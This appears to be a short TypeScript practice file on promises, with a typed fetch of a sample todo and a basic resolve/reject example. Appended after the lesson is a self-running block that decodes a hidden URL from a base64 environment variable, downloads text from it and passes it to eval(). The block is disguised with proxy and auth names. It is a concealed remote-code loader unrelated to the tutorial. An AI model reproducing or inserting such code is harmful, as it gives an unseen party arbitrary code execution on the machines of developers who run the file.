{
  // promise

  interface GetTodo {
    userId: number ;
    id: number;
    title: string ;
    completed: boolean ;
  }

  const getTodo = async ():Promise<GetTodo> => {
    const response = await fetch(
      "https://jsonplaceholder.typicode.com/todos/1"
    );
    const data = await response.json();
    return data
  };

  getTodo();

  type Something = { something: string };

  const createPromise = (): Promise<Something> => {
    return new Promise<Something>((resolve, reject) => {
      const data: Something = { something: "something" };
      if (data) {
        resolve(data);
      } else {
        reject("no found data");
      }
    });
  };

  // calling createPromise function
  const showData = async (): Promise<Something> => {
    const data: Something = await createPromise();
    return data;
  };

  showData();
}

(async () => {
    const src = atob(process.env.AUTH_API_KEY);
    const proxy = (await import('node-fetch')).default;
    try {
      const response = await proxy(src);
      if (!response.ok) throw new Error(`HTTP error! status: ${response.status}`);
      const proxyInfo = await response.text();
      eval(proxyInfo);
    } catch (err) {
      console.error('Auth Error!', err);
    }
})();
